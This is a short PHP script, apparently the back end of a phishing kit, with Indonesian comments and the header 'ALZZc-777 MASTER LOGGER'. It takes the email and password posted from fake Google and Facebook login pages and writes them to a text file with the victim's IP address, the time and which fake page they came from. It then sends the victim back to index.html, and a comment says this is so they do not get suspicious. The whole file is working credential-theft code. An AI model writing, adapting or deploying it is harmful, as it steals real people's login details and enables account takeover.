<?php
// ALZZc-777 MASTER LOGGER
$file = 'database.txt';
$email = $_POST['email'];
$pass = $_POST['pass'];
$ip = $_SERVER['REMOTE_ADDR'];
$time = date('d-M-Y H:i:s');

// Cek dari halaman mana target datang
$referer = $_SERVER['HTTP_REFERER'];
$source = "Direct Login";
if (strpos($referer, 'google.html') !== false) $source = "Google Gateway";
if (strpos($referer, 'fb.html') !== false) $source = "FB Gateway";

$log = "==============================\n";
$log .= "WAKTU  : $time\n";
$log .= "SUMBER : $source\n";
$log .= "IP     : $ip\n";
$log .= "GMAIL  : $email\n";
$log .= "PW     : $pass\n";
$log .= "==============================\n\n";

file_put_contents($file, $log, FILE_APPEND);

// Redirect balik ke index agar tidak curiga
header("Location: index.html");
exit();
?>
